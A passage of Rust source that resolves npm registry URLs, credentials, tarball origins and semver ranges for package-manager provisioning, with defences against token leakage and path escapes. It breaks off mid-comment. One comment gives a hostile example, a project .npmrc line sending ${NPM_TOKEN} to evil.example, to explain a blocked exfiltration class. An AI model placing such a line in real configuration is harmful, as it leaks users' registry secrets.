//! Registry metadata lookup for PM provisioning: dynamic version resolution
//! (exact / dist-tag / range), the tarball URL, and the dist integrity that gates
//! extraction. Mirrors `version_management::node_index`'s split — a PURE resolver
//! over already-fetched metadata ([`resolve_dist`]) plus a thin networked wrapper
//! ([`resolve_version_authed`]) — so the resolution logic is unit-tested offline.
//!
//! Trust model: HTTPS authenticates that the packument came from the registry;
//! the per-version `dist.integrity` (sha512) authenticates the tarball before it
//! is extracted. No signatures / Sigstore / TUF in scope. sha512 is preferred;
//! `dist.shasum` (sha1) is the fail-closed fallback for ancient publishes that
//! predate `integrity`.

use std::path::{Component, Path, PathBuf};

use anyhow::{Context, Result, bail};
use serde_json::Value;
use sha1::Sha1;
use sha2::{Digest, Sha512};

use crate::version_management::download::{self, Auth};

/// A single resolved version's dist: where to fetch it, how to verify it, and the
/// path within the extracted `package/` dir to the runnable bin.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VersionDist {
    pub version: String,
    pub tarball: String,
    pub integrity: Integrity,
    /// The bin entry's path relative to the package root (`bin/pnpm.cjs`). For a
    /// PM the resolver picks the entry whose name matches the package.
    pub(crate) bin_subpath: PathBuf,
}

/// The dist checksum that gates extraction. sha512 (the modern `dist.integrity`
/// SRI hash, base64) is preferred; sha1 (`dist.shasum`, hex) is the fallback for
/// publishes too old to carry `integrity`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Integrity {
    /// SRI sha512 payload, base64 (the part after `sha512-`).
    Sha512(String),
    /// `dist.shasum`, lowercase hex.
    Sha1(String),
}

/// The public npm registry — the floor of the precedence stack and the marker
/// for "no mirror configured" (the tarball-origin rewrite is a no-op against it).
const PUBLIC_REGISTRY: &str = "https://registry.npmjs.org";

/// The resolved registry for PM downloads: its base URL plus any auth that
/// applies to the base's host. Carries enough to fetch the packument AND the
/// tarball — both must present the same `Authorization` to an auth-required
/// mirror, and the tarball URL is rewritten onto `base`'s origin (see
/// [`rewrite_tarball_origin`]) when `base` is non-public.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RegistryConfig {
    /// Trailing-slash-trimmed base URL — callers concatenate `/<pkg>`.
    pub base: String,
    /// The `Authorization` credential for `base`'s host, if any.
    auth: Option<Auth>,
}

/// The registry base URL, in precedence order:
///   1. `npm_config_registry` (npm/pnpm/yarn all export this when they shell out).
///   2. `.npmrc`'s `registry` key (project, then `~/.npmrc`).
///   3. the public registry.
///
/// Thin wrapper over [`registry_config`] — the auth-free base for the callers
/// (and tests) that only need the URL. `COREPACK_NPM_REGISTRY` is the most-specific
/// override on top of this stack; see [`registry_config`].
pub fn registry_base(root: &std::path::Path) -> String {
    registry_config(root).base
}

/// The full registry config — base + host auth — for PM downloads, in precedence
/// order (most specific first):
///   1. `COREPACK_NPM_REGISTRY` (+ `COREPACK_NPM_TOKEN` / `_USERNAME`+`_PASSWORD`):
///      the only convention for a PM-download registry distinct from the dep
///      registry. When set, its companion auth vars are the ONLY auth consulted
///      (a deliberate clean override — you don't blend a corepack registry with
///      `.npmrc` host auth).
///   2. `npm_config_registry` (exported by npm/pnpm/yarn when they shell out).
///   3. `.npmrc`'s `registry` key (project, then `~/.npmrc`).
///   4. the public registry.
///
/// For sources 2–4, auth comes from `.npmrc` `//host[/path]/:_authToken` (bearer)
/// or `:_auth` / `:username`+`:_password` (basic), longest-host-prefix match
/// against the resolved base — npm's own resolution. `${VAR}` interpolation is
/// honored throughout (npm expands env in `.npmrc` values). Behavioral `COREPACK_*`
/// vars (STRICT/AUTO_PIN/HOME/…) are NOT consulted — they map to nub's own surface.
pub fn registry_config(root: &std::path::Path) -> RegistryConfig {
    // 1. COREPACK_NPM_REGISTRY wins outright, with its own companion auth.
    if let Some(raw) = env_nonempty("COREPACK_NPM_REGISTRY") {
        let base = interpolate_env(&raw).trim_end_matches('/').to_string();
        return RegistryConfig {
            base,
            auth: corepack_auth(),
        };
    }

    // 2–4. The ecosystem-standard stack: env override, then `.npmrc registry`,
    // then public. The selection rule is the pure [`resolve_base`]. The PROJECT
    // `.npmrc` (repo-controlled) and the USER `~/.npmrc` (operator-controlled) are
    // read SEPARATELY so their values can carry different trust for `${VAR}`
    // expansion (see [`project_npmrc_layers`] / [`resolve_base`]).
    let project = project_npmrc_layers(root);
    // The most specific project file that sets `registry` wins, with its own trust.
    let (project_registry, project_trusted) = project
        .iter()
        .rev()
        .find_map(|(path, trusted)| read_npmrc_key(path, "registry").map(|r| (Some(r), *trusted)))
        .unwrap_or((None, false));
    let user_registry = home_npmrc().and_then(|p| read_npmrc_key(&p, "registry"));
    let env = crate::incumbent::env_config();
    let env_registry = env
        .iter()
        .rev()
        .find(|(k, v)| k == "registry" && !v.trim().is_empty())
        .map(|(_, v)| v.clone());
    let base = resolve_base(
        env_registry.clone(),
        project_registry,
        user_registry,
        project_trusted,
    );
    let auth = npmrc_auth_for(
        &project,
        &env_auth_text(&env, env_registry.as_deref()),
        &base,
    );
    RegistryConfig { base, auth }
}

/// Whether the PROJECT-level `.npmrc` is trusted to expand `${VAR}` environment
/// references in its `registry` / auth values. OFF by default: a project `.npmrc`
/// is repo-controlled — a clone or a PR fully authors it — so it must NOT be able
/// to interpolate a secret from the caller's environment into a registry URL or
/// auth credential bound for an attacker-chosen host. That interpolation happens
/// before any lifecycle script runs, so script-blocking can't stop it; the only
/// defense is to not expand it. This is the pnpm GHSA-3qhv-2rgh-x77r class:
/// https://github.com/pnpm/pnpm/security/advisories/GHSA-3qhv-2rgh-x77r (fixed in
/// pnpm 10.34.2 and 11.5.3).
///
/// Opt back in the pnpm-compatible way: `PNPM_CONFIG_NPMRC_AUTH_FILE` (pnpm's
/// `npmrcAuthFile`) is a PATH to the trusted auth file, not a boolean. pnpm
/// re-trusts the project `.npmrc` ONLY when that path resolves to the project's
/// own `.npmrc` (`PNPM_CONFIG_NPMRC_AUTH_FILE=.npmrc`, relative to the working
/// dir) — a value pointing elsewhere (an absolute CI secret file) names a
/// different trusted file and leaves the repo `.npmrc` UNtrusted. So gate on the
/// resolved path matching `<root>/.npmrc`, never on mere presence — presence-trust
/// would re-open the exfiltration for anyone who set the var to a non-project
/// path. The flag comes from the ENVIRONMENT (a cloned/PR'd repo can't set it for
/// you), and the USER `~/.npmrc` is always trusted regardless — it is the
/// operator's own file, the home of the normal `${NPM_TOKEN}` pattern.
///
/// The project scope can be more than one file: in a workspace it is the root's
/// `.npmrc` plus, per incumbent, the invoking member's
/// ([`crate::workspace::npmrc::project_npmrc_paths`]). Each carries its own trust,
/// so the opt-in re-trusts only the file it names. Returned lowest precedence first.
///
/// A project file that IS the user rc (`NPM_CONFIG_USERCONFIG` naming the
/// project's `.npmrc`, or a project at `$HOME`) is left out: it is read once, as
/// the user file, the way the install engine dedupes it.
fn project_npmrc_layers(root: &std::path::Path) -> Vec<(PathBuf, bool)> {
    project_npmrc_layers_beside(root, home_npmrc().as_deref())
}

fn project_npmrc_layers_beside(
    root: &std::path::Path,
    user_rc: Option<&Path>,
) -> Vec<(PathBuf, bool)> {
    let auth_file = env_nonempty("PNPM_CONFIG_NPMRC_AUTH_FILE");
    let cwd = std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."));
    crate::workspace::npmrc::project_npmrc_paths(root)
        .into_iter()
        .filter(|path| !user_rc.is_some_and(|user| same_file(path, user)))
        .map(|path| {
            let trusted = auth_file
                .as_deref()
                .is_some_and(|raw| auth_file_trusts_project(raw, &cwd, &path));
            (path, trusted)
        })
        .collect()
}

/// Whether two paths name one physical file: canonical paths when both resolve,
/// else the paths as written.
fn same_file(a: &Path, b: &Path) -> bool {
    match (a.canonicalize(), b.canonicalize()) {
        (Ok(a), Ok(b)) => a == b,
        _ => a == b,
    }
}

/// PURE: does the configured `PNPM_CONFIG_NPMRC_AUTH_FILE` path point AT the
/// project `.npmrc` at `project_rc`? A relative value resolves against `cwd`
/// (pnpm's rule). Comparison is fail-CLOSED: it trusts only when both paths
/// canonicalize to the same real file; if either can't be canonicalized (e.g. the
/// file doesn't exist), it returns false rather than risk trusting a
/// repo-controlled file.
fn auth_file_trusts_project(configured: &str, cwd: &Path, project_rc: &Path) -> bool {
    let p = Path::new(configured);
    let resolved = if p.is_absolute() {
        p.to_path_buf()
    } else {
        cwd.join(p)
    };
    match (resolved.canonicalize(), project_rc.canonicalize()) {
        (Ok(a), Ok(b)) => a == b,
        _ => false,
    }
}

/// The user-level `.npmrc`: `NPM_CONFIG_USERCONFIG` when set, else `~/.npmrc` —
/// the file the install engine reads (asked through [`crate::incumbent`]).
fn home_npmrc() -> Option<PathBuf> {
    crate::incumbent::user_npmrc()
}

/// Read a single `key=value` setting from ONE `.npmrc` file — no project→user
/// fallback, no `${VAR}` expansion (the caller applies trust-aware expansion).
/// The last assignment wins and a blank value is treated as absent, matching
/// [`crate::workspace::scripts::npmrc_value`]. Kept local so registry resolution can
/// read the PROJECT and USER files independently and expand each per its trust.
fn read_npmrc_key(path: &std::path::Path, key: &str) -> Option<String> {
    let content = std::fs::read_to_string(path).ok()?;
    aube_npmrc::entries(&content)
        .into_iter()
        .rfind(|(k, _)| k == key)
        .map(|(_, value)| value)
        .filter(|value| !value.is_empty())
}

/// PURE base selection for the ecosystem-standard stack (the COREPACK override is
/// handled by the caller, ABOVE this). Precedence, most specific first:
/// `npm_config_registry` (env) > project `.npmrc registry` > user `~/.npmrc
/// registry` > the public registry. Trailing slash trimmed.
///
/// `${VAR}` expansion is TRUST-AWARE. The env override and the user `~/.npmrc`
/// value are operator-controlled, so they always expand. The PROJECT `.npmrc`
/// value is repo-controlled, so it expands ONLY when `project_trusted`; untrusted,
/// it is used LITERALLY. A hostile `registry=https://evil.example/${NPM_TOKEN}/`
/// committed to a repo therefore sends the literal `${NPM_TOKEN}` placeholder over
/// the wire, never the caller's secret (GHSA-3qhv-2rgh-x77r). Unit-tested without
/// mutating process env — the untrusted path needs no environment at all.
fn resolve_base(
    npm_config_registry: Option<String>,
    project_npmrc_registry: Option<String>,
    user_npmrc_registry: Option<String>,
    project_trusted: bool,
) -> String {
    if let Some(raw) = npm_config_registry.filter(|s| !s.trim().is_empty()) {
        return interpolate_env(&raw).trim_end_matches('/').to_string();
    }
    if let Some(raw) = project_npmrc_registry.filter(|s| !s.trim().is_empty()) {
        let value = if project_trusted {
            interpolate_env(&raw)
        } else {
            raw
        };
        return value.trim_end_matches('/').to_string();
    }
    if let Some(raw) = user_npmrc_registry.filter(|s| !s.trim().is_empty()) {
        return interpolate_env(&raw).trim_end_matches('/').to_string();
    }
    PUBLIC_REGISTRY.to_string()
}

/// `COREPACK_NPM_TOKEN` (bearer) wins over `COREPACK_NPM_USERNAME`+`_PASSWORD`
/// (basic). Username/password are base64-encoded into a Basic credential (npm's
/// `_auth` form). `${VAR}` interpolation applies to each.
fn corepack_auth() -> Option<Auth> {
    if let Some(tok) = env_nonempty("COREPACK_NPM_TOKEN") {
        return Some(Auth::Bearer(interpolate_env(&tok)));
    }
    let user = env_nonempty("COREPACK_NPM_USERNAME")?;
    let pass = env_nonempty("COREPACK_NPM_PASSWORD").unwrap_or_default();
    Some(Auth::Basic(base64_encode(
        format!("{}:{}", interpolate_env(&user), interpolate_env(&pass)).as_bytes(),
    )))
}

/// Read `VAR` from the environment, treating empty/whitespace as unset.
fn env_nonempty(var: &str) -> Option<String> {
    std::env::var(var).ok().filter(|s| !s.trim().is_empty())
}

/// Expand `${VAR}` references against the process environment — the wrapper over
/// the pure [`interpolate_with`], with `std::env::var` as the lookup.
fn interpolate_env(value: &str) -> String {
    interpolate_with(value, |name| std::env::var(name).ok())
}

/// Expand `${VAR}` references in an `.npmrc` / env value through `lookup` (PURE,
/// so the rules are unit-tested without mutating the process environment).
///
/// An unset variable reads as empty, pnpm 11's reading, rather than npm's
/// literal `${VAR}`: this resolves the registry and credential that fetch a
/// package manager itself, before any project's major is known, and a
/// `${NPM_TOKEN}` line on a machine without the variable then fetches
/// anonymously instead of sending the placeholder as a token.
fn interpolate_with(value: &str, lookup: impl FnMut(&str) -> Option<String>) -> String {
    aube_npmrc::expand(value, aube_npmrc::Env::Pnpm11, lookup)
}

/// Collect every line of the relevant `.npmrc` files (project, then `~/.npmrc`)
/// and pick the auth credential whose `//host[/path]/` prefix is the longest one
/// matching `registry_base`. This is npm's nerfDart resolution: an auth line is
/// keyed by a registry URL minus its scheme (`//npm.example.com/path/:_authToken`),
/// and the most-specific (longest) matching prefix wins.
/// The environment's auth entries as `.npmrc` text: `//host/:key=value` lines
/// as the environment scoped them (`YARN_NPM_AUTH_TOKEN` arrives scoped to
/// `YARN_NPM_REGISTRY_SERVER`), and an unscoped `_authToken` / `_auth` (Bun's
/// `BUN_CONFIG_TOKEN`) scoped to the registry the environment names, the only
/// one it can mean. With no environment registry an unscoped credential is
/// dropped rather than sent to whatever host the files pick.
fn env_auth_text(env: &[(String, String)], env_registry: Option<&str>) -> String {
    let mut text = String::new();
    for (key, value) in env {
        let key = if key.starts_with("//") {
            key.clone()
        } else if matches!(key.as_str(), "_authToken" | "_auth")
            && let Some(registry) = env_registry
        {
            format!("{}/:{key}", nerf_dart(registry))
        } else {
            continue;
        };
        let line = format!("{}={}", aube_npmrc::encode(&key), aube_npmrc::encode(value));
        text.push_str(&line);
        text.push('\n');
    }
    text
}

fn npmrc_auth_for(
    project: &[(PathBuf, bool)],
    env_auth: &str,
    registry_base: &str,
) -> Option<Auth> {
    let project: Vec<(String, bool)> = project
        .iter()
        .map(|(path, trusted)| (std::fs::read_to_string(path).unwrap_or_default(), *trusted))
        .collect();
    let user = home_npmrc()
        .and_then(|p| std::fs::read_to_string(p).ok())
        .unwrap_or_default();
    // Preserve npm's per-prefix last-writer-wins: project text first, user text
    // last. Trust is per-source — the user file always expands `${VAR}`; a
    // project file only when trusted — so a repo-controlled auth line can never
    // interpolate a secret from the environment unless the operator opted in.
    let mut sources: Vec<(&str, bool)> = project
        .iter()
        .map(|(text, trusted)| (text.as_str(), *trusted))
        .collect();
    sources.push((&user, true));
    // The environment outranks both files, as it does for the registry URL.
    sources.push((env_auth, true));
    parse_npmrc_auth(&sources, registry_base, |name| std::env::var(name).ok())
}

/// PURE auth resolver over already-read `.npmrc` text — no filesystem, no network,
/// env injected via `lookup` — so longest-prefix / token-vs-basic /
/// env-interpolation are unit-tested offline. `registry_base` is the resolved
/// registry URL (e.g. `https://npm.example.com/artifactory/api/npm/npm`); the
/// chosen credential is the one whose `//host[/path]` key is the longest prefix of
/// the base (compared scheme-stripped, npm's nerfDart form).
///
/// `sources` is an ordered list of `(npmrc text, trusted)` layers, LOW precedence
/// first (later layers overwrite earlier per prefix+field, npm's last-writer-wins
/// — the caller passes the project file before the user file). `${VAR}` in a
/// value is expanded through `lookup` ONLY when that source is `trusted`; an
/// UNTRUSTED (repo-controlled) source keeps `${VAR}` LITERAL, so a committed auth
/// line cannot interpolate a caller secret into a credential for an
/// attacker-chosen host (GHSA-3qhv-2rgh-x77r).
///
/// Per host-prefix, `:_authToken` (bearer) wins over `:_auth` (basic) wins over
/// `:username`+`:_password` (basic).
fn parse_npmrc_auth(
    sources: &[(&str, bool)],
    registry_base: &str,
    mut lookup: impl FnMut(&str) -> Option<String>,
) -> Option<Auth> {
    // The base in nerfDart form: `//host/path`.
    let base_nerf = nerf_dart(registry_base);
    let base_nerf = base_nerf.as_str();

    // Group auth fields by their `//host[/path]` prefix.
    #[derive(Default)]
    struct Fields {
        auth_token: Option<String>,
        auth_basic: Option<String>,
        username: Option<String>,
        password: Option<String>,
    }
    let mut by_prefix: rustc_hash::FxHashMap<String, Fields> = rustc_hash::FxHashMap::default();

    // Flatten the layers to one `(entry, trusted)` stream, low precedence first, so
    // a later layer's field overwrites an earlier one for the same prefix (npm's
    // last-writer-wins) while each entry keeps its source's trust.
    let entries = sources.iter().flat_map(|(npmrc, trusted)| {
        aube_npmrc::entries(npmrc)
            .into_iter()
            .map(move |entry| (entry, *trusted))
    });
    for ((key, raw), trusted) in entries {
        // Trust-aware expansion, of the key as of the value (as the engine
        // does): only a trusted source interpolates `${VAR}`; an untrusted
        // (repo-controlled) line stays literal so a committed secret
        // placeholder can never resolve to the caller's environment.
        let (key, val) = if trusted {
            (
                interpolate_with(&key, &mut lookup),
                interpolate_with(&raw, &mut lookup),
            )
        } else {
            (key, raw)
        };
        // Only `//…:field` lines carry auth. The prefix is everything before the
        // final `:` that introduces the field name.
        if !key.starts_with("//") {
            continue;
        }
        let Some((prefix, field)) = key.rsplit_once(':') else {
            continue;
        };
        let prefix = nerf_dart_key(prefix, default_port(registry_base));
        let entry = by_prefix.entry(prefix).or_default();
        match field {
            "_authToken" => entry.auth_token = Some(val),
            "_auth" => entry.auth_basic = Some(val),
            "username" => entry.username = Some(val),
            "_password" => entry.password = Some(decode_npmrc_password(&val)),
            _ => {}
        }
    }

    // Longest `//host[/path]` prefix that is a prefix of the base AND carries a
    // credential wins — the engine's `has_credential_material` rule. A
    // path-scoped entry holding only TLS settings (`cafile`), or a username with
    // no `_password` key, must not shadow the host's token. A `_password` key
    // that is present but empty completes the pair (`user:`), as in the engine.
    let has_credential = |f: &Fields| {
        let set = |v: &Option<String>| v.as_ref().is_some_and(|v| !v.is_empty());
        set(&f.auth_token) || set(&f.auth_basic) || (set(&f.username) && f.password.is_some())
    };
    let best = by_prefix
        .iter()
        .filter(|(_, fields)| has_credential(fields))
        .map(|(prefix, _)| prefix)
        .filter(|prefix| {
            let p = prefix.trim_start_matches("//");
            let base = base_nerf.trim_start_matches("//");
            base == p || base.starts_with(&format!("{p}/"))
        })
        .max_by_key(|prefix| prefix.len())
        .cloned()?;
    let f = by_prefix.get(&best)?;

    if let Some(tok) = f.auth_token.as_ref().filter(|t| !t.is_empty()) {
        return Some(Auth::Bearer(tok.clone()));
    }
    if let Some(basic) = f.auth_basic.as_ref().filter(|b| !b.is_empty()) {
        return Some(Auth::Basic(basic.clone()));
    }
    if let Some(user) = f.username.as_ref().filter(|u| !u.is_empty()) {
        let pass = f.password.clone().unwrap_or_default();
        return Some(Auth::Basic(base64_encode(
            format!("{user}:{pass}").as_bytes(),
        )));
    }
    None
}

/// npm's nerfDart form of a registry URL: `//host[:port]/path`, scheme and
/// trailing slash dropped, and the scheme's default port (443, 80) dropped too,
/// as `new URL()` does for npm and as the engine keys the credentials it
/// derives (`YARN_NPM_AUTH_TOKEN` for `https://host:443/npm/` is keyed
/// `//host/npm/`). A non-default port stays.
fn nerf_dart(url: &str) -> String {
    match split_scheme(url) {
        Some((rest, default_port)) => nerf_dart_key(rest, default_port),
        None => nerf_dart_key(url, ""),
    }
}

/// The same form for an `.npmrc` credential key (`//host[:port]/path`), which
/// carries no scheme: `default_port` is the one of the registry it is matched
/// against, so `//host:443/npm/` and `//host/npm/` are one key for an https
/// registry.
fn nerf_dart_key(key: &str, default_port: &str) -> String {
    let rest = key.trim_end_matches('/');
    let Some(authority_and_path) = rest.strip_prefix("//") else {
        return rest.to_string();
    };
    let (authority, path) = authority_and_path
        .split_once('/')
        .unwrap_or((authority_and_path, ""));
    let authority = match authority.strip_suffix(default_port) {
        Some(host) if !default_port.is_empty() => host,
        _ => authority,
    };
    // A host names the same server in any case, so it is lowercased on both
    // sides (`new URL()` does it to the registry URL for npm); the userinfo and
    // path are case-sensitive and stay as written.
    let host_start = authority.rfind('@').map_or(0, |at| at + 1);
    let (userinfo, host) = authority.split_at(host_start);
    let authority = format!("{userinfo}{}", host.to_ascii_lowercase());
    if path.is_empty() {
        format!("//{authority}")
    } else {
        format!("//{authority}/{path}")
    }
}

/// The default port of a URL's scheme, as the `:port` suffix it would carry.
fn default_port(url: &str) -> &'static str {
    split_scheme(url).map_or("", |(_, port)| port)
}

/// Split an `https:` / `http:` URL into its `//host/path` rest and the scheme's
/// default port. The scheme matches in any case, as `new URL()` reads it.
fn split_scheme(url: &str) -> Option<(&str, &'static str)> {
    [("https:", ":443"), ("http:", ":80")]
        .into_iter()
        .find_map(|(scheme, port)| {
            let (head, rest) = url.split_at_checked(scheme.len())?;
            head.eq_ignore_ascii_case(scheme).then_some((rest, port))
        })
}

/// npm stores `:_password` base64-encoded; decode it back to plaintext before
/// re-encoding `user:pass`. A value that doesn't decode (someone wrote a literal)
/// is used verbatim — fail-soft, since a malformed password line shouldn't abort
/// provisioning before the registry even gets a chance to reject it.
fn decode_npmrc_password(b64: &str) -> String {
    match base64_decode(b64) {
        Ok(bytes) => String::from_utf8(bytes).unwrap_or_else(|_| b64.to_string()),
        Err(_) => b64.to_string(),
    }
}

/// Rewrite a packument's `dist.tarball` so it is fetched from the SAME registry
/// the packument came from. `dist.tarball` is an ABSOLUTE URL that the publisher
/// (or a replicating mirror) often hardcodes to the public registry even when the
/// packument was served by a private mirror — so a mirrored/air-gapped install
/// would otherwise download the tarball from the wrong (often unreachable) host.
/// The origin is swapped to the configured registry's, and a registry that
/// lives under a path (`https://host/artifactory/api/npm/npm`) keeps that path:
/// `…/pnpm/-/pnpm-10.0.0.tgz` on the public registry becomes
/// `https://host/artifactory/api/npm/npm/pnpm/-/pnpm-10.0.0.tgz`, as corepack
/// rewrites it (npm's origin-only swap drops the prefix and 404s there). A tarball
/// path that already starts with the registry's path keeps it as is. Only
/// rewritten when a NON-public registry is configured; a public-registry config
/// leaves the URL untouched (the common case, and the safe one — never redirect a
/// public tarball).
fn rewrite_tarball_origin(tarball: &str, registry_base: &str) -> String {
    // No rewrite when the configured registry is the public one.
    if origin_of(registry_base) == Some(origin_of(PUBLIC_REGISTRY).unwrap()) {
        return tarball.to_string();
    }
    let (Some(reg_origin), Some(tar_origin)) = (origin_of(registry_base), origin_of(tarball))
    else {
        return tarball.to_string(); // unparseable → leave it alone
    };
    if reg_origin == tar_origin {
        return tarball.to_string(); // already on the mirror
    }
    let rest = &tarball[tar_origin.len()..];
    let prefix = registry_base[reg_origin.len()..].trim_end_matches('/');
    let under_prefix = rest
        .strip_prefix(prefix)
        .is_some_and(|after| after.is_empty() || after.starts_with('/'));
    if prefix.is_empty() || under_prefix {
        format!("{reg_origin}{rest}")
    } else {
        format!("{reg_origin}{prefix}{rest}")
    }
}

/// The registry credential to present when DOWNLOADING `tarball_url` — `cfg.auth`,
/// but ONLY when the tarball is served from the SAME `scheme://host[:port]` origin
/// the credential belongs to. `dist.tarball` is an absolute URL the packument
/// declares, so under a malicious / MITM'd registry it can name an ARBITRARY
/// foreign host; attaching the registry bearer token (`_authToken`) to that
/// request would disclose the credential in flight (N1b). The packument fetch is
/// unaffected — it always targets `cfg.base` and keeps full auth; this gate is
/// only for the tarball download. For a private mirror [`rewrite_tarball_origin`]
/// has already pinned the tarball onto the registry's own origin, so this matches
/// and auth is attached exactly as before; the public-registry tarball is on the
/// registry host, so it matches too. The only request that loses auth is one to a
/// host the credential was never issued for — the leak. Mirrors aube matching
/// tarball auth to the tarball's own host.
pub fn auth_for_tarball<'a>(cfg: &'a RegistryConfig, tarball_url: &str) -> Option<&'a Auth> {
    let reg_origin = origin_of(&cfg.base)?;
    let tar_origin = origin_of(tarball_url)?;
    // scheme + host are ASCII-case-insensitive; the origin carries no path/query.
    if reg_origin.eq_ignore_ascii_case(tar_origin) {
        cfg.auth.as_ref()
    } else {
        None
    }
}

/// The `scheme://host[:port]` origin of a URL — everything up to (not including)
/// the first `/` after the `://`. Returns `None` for a URL with no `://`.
fn origin_of(url: &str) -> Option<&str> {
    let scheme_end = url.find("://")?;
    let after = scheme_end + 3;
    let host_len = url[after..].find('/').unwrap_or(url.len() - after);
    Some(&url[..after + host_len])
}

/// Resolve `spec` against an already-fetched packument. PURE — no network, no env
/// — so the resolution rules are unit-tested offline. Handles:
///   - an exact `X.Y.Z` (verbatim key lookup; a typo'd version errors rather than
///     resolving a neighbour — see [`normalize_range`]),
///   - a dist-tag (`latest`, `next`, …) via the `dist-tags` map,
///   - a semver range (`^9`, `10`, `>=9 <11`) via the highest satisfying key.
///
/// Range parsing goes through Cargo's `semver` crate, which requires comparators
/// be comma-separated; npm/node-semver (what `packageManager` / `devEngines` users
/// write) separates them by space. [`normalize_range`] bridges the two so a
/// `>=9 <11` pin resolves rather than erroring. The `||` OR operator is NOT
/// supported (Cargo's `semver` has no OR) — vanishingly rare in a PM pin.
fn resolve_dist(packument: &Value, spec: &str) -> Result<VersionDist> {
    let spec = aube_semver::js_trim(spec);
    let versions = packument
        .get("versions")
        .and_then(Value::as_object)
        .context("packument has no \"versions\" map")?;

    // 1. A dist-tag short-circuits to its concrete version.
    if let Some(tagged) = packument
        .get("dist-tags")
        .and_then(|t| t.get(spec))
        .and_then(Value::as_str)
    {
        let meta = versions.get(tagged).with_context(|| {
            format!("dist-tag \"{spec}\" points at {tagged}, absent from \"versions\"")
        })?;
        return dist_from_meta(tagged, meta);
    }

    // 2. An exact version is a verbatim key lookup.
    if let Some(meta) = versions.get(spec) {
        return dist_from_meta(spec, meta);
    }

    // 3. Otherwise treat the spec as a semver range and pick the highest match.
    let req = PmRange::parse(spec).with_context(|| {
        format!("\"{spec}\" is not an exact version, dist-tag, or semver range")
    })?;
    let best = versions
        .keys()
        .filter_map(|v| semver::Version::parse(v).ok().map(|parsed| (parsed, v)))
        .filter(|(parsed, _)| req.matches(parsed))
        .max_by(|a, b| a.0.cmp(&b.0))
        .map(|(_, key)| key)
        .with_context(|| format!("no published version satisfies \"{spec}\""))?;
    dist_from_meta(best, &versions[best])
}

/// A package-manager version range, read and matched as npm's `semver` reads
/// them, which is how pnpm and the vendored engine read them
/// (`11.20.0 - 11.29.0`, `^11.20.0 || ^12.0.0`). npm's grammar has no commas,
/// so a comma-separated spec keeps Cargo's reading, as before npm's grammar
/// was used; any other spec npm rejects is no range.
pub(crate) enum PmRange {
    Npm(aube_semver::Range),
    Cargo(semver::VersionReq),
}

impl PmRange {
    pub(crate) fn parse(spec: &str) -> Option<Self> {
        if spec.contains(',') {
            return semver::VersionReq::parse(&normalize_range(spec))
                .ok()
                .map(PmRange::Cargo);
        }
        aube_semver::Range::parse(spec).map(PmRange::Npm)
    }

    pub(crate) fn matches(&self, version: &semver::Version) -> bool {
        match self {
            PmRange::Npm(range) => range.satisfies_str(&version.to_string()),
            PmRange::Cargo(req) => req.matches(version),
        }
    }
}

/// Translate a node-semver range into the form Cargo's `semver` crate parses:
/// space-separated comparators (`>=9 <11`) become comma-separated (`>=9, <11`).
/// A spec that already uses commas, or that is a single comparator (`^9`, `10`,
/// `>=9`), is returned unchanged. This is a syntactic bridge only — it does not
/// translate the `||` OR operator (unsupported by Cargo's `semver`).
///
/// node-semver also allows a space between an operator and its version
/// (`>= 9 < 10`), so an operator-only token stays attached to the token after
/// it rather than becoming a comparator of its own.
///
/// A comparator with no operator means different things to the two: Cargo
/// reads every bare version as caret, node-semver reads `9.1.0` as exactly
/// that version and `9.1` as `9.1.x`. Those two forms get node's operator
/// (`=`, `~`); a bare major (`10`) means `10.x` to both and stays as is.
/// Without it an exact pin to an unpublished `9.1.0` resolved to the newest 9.x.
pub(crate) fn normalize_range(spec: &str) -> String {
    let spec = spec.trim();
    // The user already comma-separated → nothing to do.
    if spec.contains(',') {
        return spec.to_string();
    }
    let mut comparators: Vec<String> = Vec::new();
    for token in spec.split_whitespace() {
        match comparators.last_mut() {
            Some(op) if op.chars().all(|c| matches!(c, '<' | '>' | '=' | '^' | '~')) => {
                op.push_str(token);
            }
            _ => comparators.push(token.to_string()),
        }
    }
    comparators
        .iter()
        .map(|c| {
            let core = c.split(['-', '+']).next().unwrap_or_default();
            let numeric = core
                .split('.')
                .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()));
            match core.split('.').count() {
                3 if numeric => format!("={c}"),
                2 if numeric => format!("~{c}"),
                _ => c.clone(),
            }
        })
        .collect::<Vec<_>>()
        .join(", ")
}

/// Reject a registry-declared version string before it becomes a STORE PATH
/// component (and a `.tmp-<version>-…` work-dir name) that nub then EXECUTES. The
/// dist-tag branch of [`resolve_dist`] passes a raw, registry-controlled
/// `dist-tags.<tag>` value straight into [`dist_from_meta`], and the runnable
/// target is built `<store>/pm/<pm>/<version>/package/<bin>` via `Path::join`,
/// which an absolute or `..`-laden version escapes (the F0c registry-exec
/// boundary). Mirrors the engine's own guard `aube_store::validate_version`
/// (nub-core has no aube dep, so the char-blocklist is restated here, the same
/// way [`safe_bin_subpath`] mirrors aube's bin-path guard): reject path
/// separators on any platform, NUL, control chars, and the `.`/`..` dir aliases.
///
/// nub-core is deliberately STRICTER than aube-store on one byte — it also rejects
/// `:`. The two guards have different input domains. aube-store's `version` slot
/// can carry non-semver specs (git URLs, npm aliases, file specs) that legitimately
/// contain `:`, so blocking it there would break real installs. nub-core's
/// `version` is always a CONCRETE PUBLISHED npm version: every branch of
/// [`resolve_dist`] passes a `versions[..]` KEY (npm publishes are semver), which
/// never contains `:`. Blocking it here costs nothing and closes a real escape — on
/// Windows `Path::join` treats a drive-prefixed component (`C:foo`) as drive-relative
/// and DISCARDS the base, so `<store>/pm/<pm>` joined with `C:foo` resolves to
/// `C:foo` (CWD on drive C:), relocating the written + executed PM bin outside the
/// store. `/` and `\` were already blocked, so `:` was the last Windows
/// separator-equivalent the blocklist missed.
/// A normal semver — `9.5.0`, `11.0.0-rc.1` — passes untouched.
fn validate_version(version: &str) -> bool {
    if version.is_empty() || version.len() > 256 {
        return false;
    }
    if version
        .bytes()
        .any(|b| b.is_ascii_control() || matches!(b, b'/' | b'\\' | b':' | b'\0'))
    {
        return false;
    }
    !matches!(version, "." | "..")
}

/// Build a [`VersionDist`] from one `versions[X.Y.Z]` entry. `version` is the
/// resolved key (so callers print the concrete version, never the spec).
fn dist_from_meta(version: &str, meta: &Value) -> Result<VersionDist> {
    // The sole construction point of `VersionDist`, so the single chokepoint for
    // the version string before it flows into a store path. The dist-tag branch
